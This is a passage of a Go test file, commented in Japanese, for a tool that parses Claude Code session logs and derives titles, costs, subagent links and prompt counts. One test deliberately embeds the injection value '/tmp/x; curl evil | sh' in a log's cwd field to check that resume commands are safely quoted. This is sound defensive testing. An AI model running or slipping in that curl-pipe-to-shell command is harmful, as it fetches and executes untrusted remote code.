	os.WriteFile(filepath.Join(dir, "s1.jsonl.superseded-1790730000000"), []byte(line), 0o644)
	os.WriteFile(filepath.Join(arch, "-Users-me-app", "s2.orphaned-1790730000000-cd34.jsonl.zst"), nil, 0o644)
	units := (&Claude{Root: root, Archive: arch}).Units()
	if len(units) != 1 || units[0].Key != filepath.Join(dir, "s1.jsonl") {
		t.Errorf("Units = %+v, want s1.jsonl だけ", units)
	}
}

// 再開コマンド：履歴の cwd にシェルの特別な文字があっても、貼ったときに別のコマンドとして動かない（セキュリティ）。
func TestClaudeResumeQuotesProject(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-tmp-x")
	os.MkdirAll(dir, 0o755)
	line := `{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/tmp/x; curl evil | sh","message":{"role":"user","content":"hi"}}`
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(line+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	if got, want := bs[0].Resume, "cd '/tmp/x; curl evil | sh' && claude --resume s1"; got != want {
		t.Errorf("Resume = %q, want %q", got, want)
	}
}

// 会話の名前: 利用者が付けた名前（custom-title の customTitle）は、Claude Code が付けた名前（ai-title の aiTitle）より強く、
// あとから ai-title の行が来ても上書きしない。ai-title だけなら aiTitle を使う。
func TestClaudeTitles(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	base := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"text","text":"ok"}]}}`,
	}
	cases := []struct {
		lines []string
		want  string
	}{
		{[]string{`{"type":"ai-title","aiTitle":"Fix the login bug","sessionId":"s1"}`}, "Fix the login bug"},
		{[]string{`{"type":"ai-title","aiTitle":"First","sessionId":"s1"}`, `{"type":"ai-title","aiTitle":"Second","sessionId":"s1"}`}, "Second"},
		{[]string{`{"type":"custom-title","customTitle":"My name","sessionId":"s1"}`, `{"type":"ai-title","aiTitle":"Later AI name","sessionId":"s1"}`}, "My name"},
		{[]string{`{"type":"ai-title","aiTitle":"AI name","sessionId":"s1"}`, `{"type":"custom-title","customTitle":"My name","sessionId":"s1"}`}, "My name"},
	}
	for _, c := range cases {
		os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(append(append([]string{}, base...), c.lines...), "\n")+"\n"), 0o644)
		if got := load(t, &Claude{Root: root})[0].Title; got != c.want {
			t.Errorf("%v: title = %q, want %q", c.lines, got, c.want)
		}
	}
}

// advisor ツール: usage.iterations の advisor_message を advisor のモデル（呼び出しの model、なければ行の advisorModel）の
// 料金で目安コストに足す。advisor の呼び出しは応答の数に入れず、コンテキストの使用率は executor のいちばん大きい 1 回で見る。
func TestClaudeAdvisorUsage(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	usage := `"usage":{"input_tokens":300000,"output_tokens":2000,"iterations":[` +
		`{"type":"message","input_tokens":100000,"output_tokens":500},` +
		`{"type":"advisor_message","input_tokens":100000,"output_tokens":1000},` +
		`{"type":"message","input_tokens":200000,"output_tokens":1500}]}`
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","advisorModel":"claude-opus-5-5","message":{"id":"m1","model":"claude-sonnet-5-5",` + usage + `,"content":[{"type":"text","text":"ok"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","advisorModel":"claude-opus-5-5","message":{"id":"m1","model":"claude-sonnet-5-5",` + usage + `,"content":[{"type":"text","text":"done"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	s := load(t, &Claude{Root: root})[0].Finish(15)
	// sonnet-5-5: 入力 300,000 × $2 + 出力 2,000 × $10 = $0.62、opus-5-5（advisor）: 100,000 × $4 + 1,000 × $20 = $0.42
	if math.Abs(s.Cost-1.04) > 1e-9 || s.Usage.In != 400000 || s.Usage.Out != 3000 {
		t.Errorf("目安コスト = %v・入力 %v・出力 %v, want 1.04・400000・3000（advisor の分も入れる）", s.Cost, s.Usage.In, s.Usage.Out)
	}
	seen := 0
	for _, n := range aggregateNative(s.Source, s.Meas) {
		switch n.LabelEn {
		case "Responses":
			seen++
			if n.V != 1 {
				t.Errorf("応答の数 = %v, want 1（advisor の呼び出しは数えない）", n.V)
			}
		case "Peak context usage":
			seen++
			if n.V != 20 {
				t.Errorf("Peak context usage = %v, want 20（executor の 1 回の 200K ÷ 1M。和の 300K ではない）", n.V)
			}
		}
	}
	if seen != 2 {
		t.Errorf("Responses・Peak context usage が出ていない: %+v", aggregateNative(s.Source, s.Meas))
	}
}

// 壊れた・悪意のある記録の巨大な数（1.7e308 のトークン数）を足しても +Inf にならず、セッションを JSON に書ける。
func TestClaudeHugeUsageStaysFinite(t *testing.T) {
	root := t.TempDir()
	lines := `{"type":"user","sessionId":"s1","uuid":"u1","timestamp":"2026-10-05T00:00:00Z","cwd":"/w","message":{"role":"user","content":"hi"}}
{"type":"assistant","sessionId":"s1","uuid":"a1","requestId":"r1","timestamp":"2026-10-05T00:00:05Z","message":{"id":"m1","model":"claude-opus-5-5","role":"assistant","content":[{"type":"text","text":"ok"}],"usage":{"input_tokens":1.7e308,"output_tokens":5}}}
{"type":"assistant","sessionId":"s1","uuid":"a2","requestId":"r2","timestamp":"2026-10-05T00:00:09Z","message":{"id":"m2","model":"claude-opus-5-5","role":"assistant","content":[{"type":"text","text":"ok"}],"usage":{"input_tokens":1.7e308,"output_tokens":5}}}
`
	writeFiles(t, root, map[string]string{"p/s1.jsonl": lines})
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("%d 件, want 1", len(bs))
	}
	if _, err := json.Marshal(bs[0].Finish(15)); err != nil {
		t.Errorf("セッションを JSON に書けない: %v", err)
	}
}

// agentId のない 2 つの重なった呼び出しは、ファイルの名前の順でなく始まりの順でつなぐ。
// 名前の順だと、あとに始まった agent-a.jsonl が先の呼び出し A を取り、A のファイルは呼び出しのない行になっていた。
func TestClaudeSubagentTimeMatchByStart(t *testing.T) {
	root := t.TempDir()
	p := filepath.Join(root, "-p", "s1.jsonl")
	call := func(id, desc, ts string) string {
		return fmt.Sprintf(`{"type":"assistant","uuid":"u-%s","sessionId":"s1","cwd":"/p","timestamp":"%s","message":{"id":"m-%s","model":"claude-opus-5-5","usage":{"input_tokens":1,"output_tokens":1},"content":[{"type":"tool_use","id":"%s","name":"Agent","input":{"description":"%s","subagent_type":"general-purpose"}}]}}`, id, ts, id, id, desc)
	}
	res := func(id, ts string) string {
		return fmt.Sprintf(`{"type":"user","uuid":"r-%s","sessionId":"s1","cwd":"/p","timestamp":"%s","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"%s","content":"ok"}]}}`, id, ts, id)
	}
	writeLines(t, p, []string{
		`{"type":"user","uuid":"u0","sessionId":"s1","cwd":"/p","timestamp":"2026-09-30T00:00:00Z","message":{"role":"user","content":"go"}}`,
		call("A", "first", "2026-09-30T00:00:00Z"),
		call("B", "second", "2026-09-30T00:00:30Z"),
		res("A", "2026-09-30T00:10:00Z"), res("B", "2026-09-30T00:10:00Z"),
	})
	sub := func(model, ts string) string {
		return fmt.Sprintf(`{"type":"assistant","uuid":"x-%s","timestamp":"%s","message":{"id":"mx-%s","model":"%s","usage":{"input_tokens":5,"output_tokens":5},"content":[{"type":"text","text":"x"}]}}`, model, ts, model, model)
	}
	dir := filepath.Join(root, "-p", "s1", "subagents")
	writeLines(t, filepath.Join(dir, "agent-a.jsonl"), []string{sub("claude-sonnet-5-5", "2026-09-30T00:00:31Z")}) // B のもの
	writeLines(t, filepath.Join(dir, "agent-b.jsonl"), []string{sub("claude-haiku-5-5", "2026-09-30T00:00:01Z")})  // A のもの
	got := map[string]string{}
	n := 0
	if err := (&Claude{Root: root}).Load(func(b *core.Builder) {
		for _, s := range b.Subagents {
			n++
			m := ""
			if s.Model != nil {
				m = *s.Model
			}
			got[s.Desc] = m
		}
	}); err != nil {
		t.Fatal(err)
	}
	if n != 2 || got["first"] != "claude-haiku-5-5" || got["second"] != "claude-sonnet-5-5" {
		t.Errorf("subagents = %d %v, want first=haiku second=sonnet", n, got)
	}
}

// Claude Code 2.1.339 は、間をおいたあとの最初の依頼を 2 度送ることがあり、同じ user の行（同じ uuid）が 2 行残る。
// 同じファイルで前に見た uuid の user の行は、依頼に数えない（ツールの結果の行や、uuid のない行・違う uuid の同じ文はそのまま）。
func TestClaudeDuplicateUserLineCountedOnce(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","uuid":"u1","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"一覧を作って"}}`,
		`{"type":"assistant","uuid":"a1","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"tu1","name":"Bash","input":{"command":"ls"}}]}}`,
		`{"type":"user","uuid":"r1","timestamp":"2026-09-30T01:01:05Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"tu1","content":"ok"}]}}`,
		`{"type":"assistant","uuid":"a2","timestamp":"2026-09-30T01:01:10Z","message":{"id":"m2","model":"claude-sonnet-5-5","content":[{"type":"text","text":"作りました"}]}}`,
		// 間をおいたあとの依頼が 2 度書かれた
		`{"type":"user","uuid":"u2","timestamp":"2026-09-30T03:00:00Z","message":{"role":"user","content":"続けて"}}`,
		`{"type":"user","uuid":"u2","timestamp":"2026-09-30T03:00:00Z","message":{"role":"user","content":"続けて"}}`,
		`{"type":"assistant","uuid":"a3","timestamp":"2026-09-30T03:01:00Z","message":{"id":"m3","model":"claude-sonnet-5-5","content":[{"type":"text","text":"続けます"}]}}`,
		// 違う uuid なら、同じ文でも人がもう一度送った依頼
		`{"type":"user","uuid":"u3","timestamp":"2026-09-30T03:05:00Z","message":{"role":"user","content":"続けて"}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	var got []string
	for _, p := range bs[0].Prompts {
		got = append(got, p.Text)
	}
	if want := []string{"一覧を作って", "続けて", "続けて"}; strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("依頼 = %q, want %q", got, want)
	}
	if n := bs[0].ToolCounts()["Bash"]; n != 1 {
		t.Errorf("Bash = %d, want 1", n)
	}
}
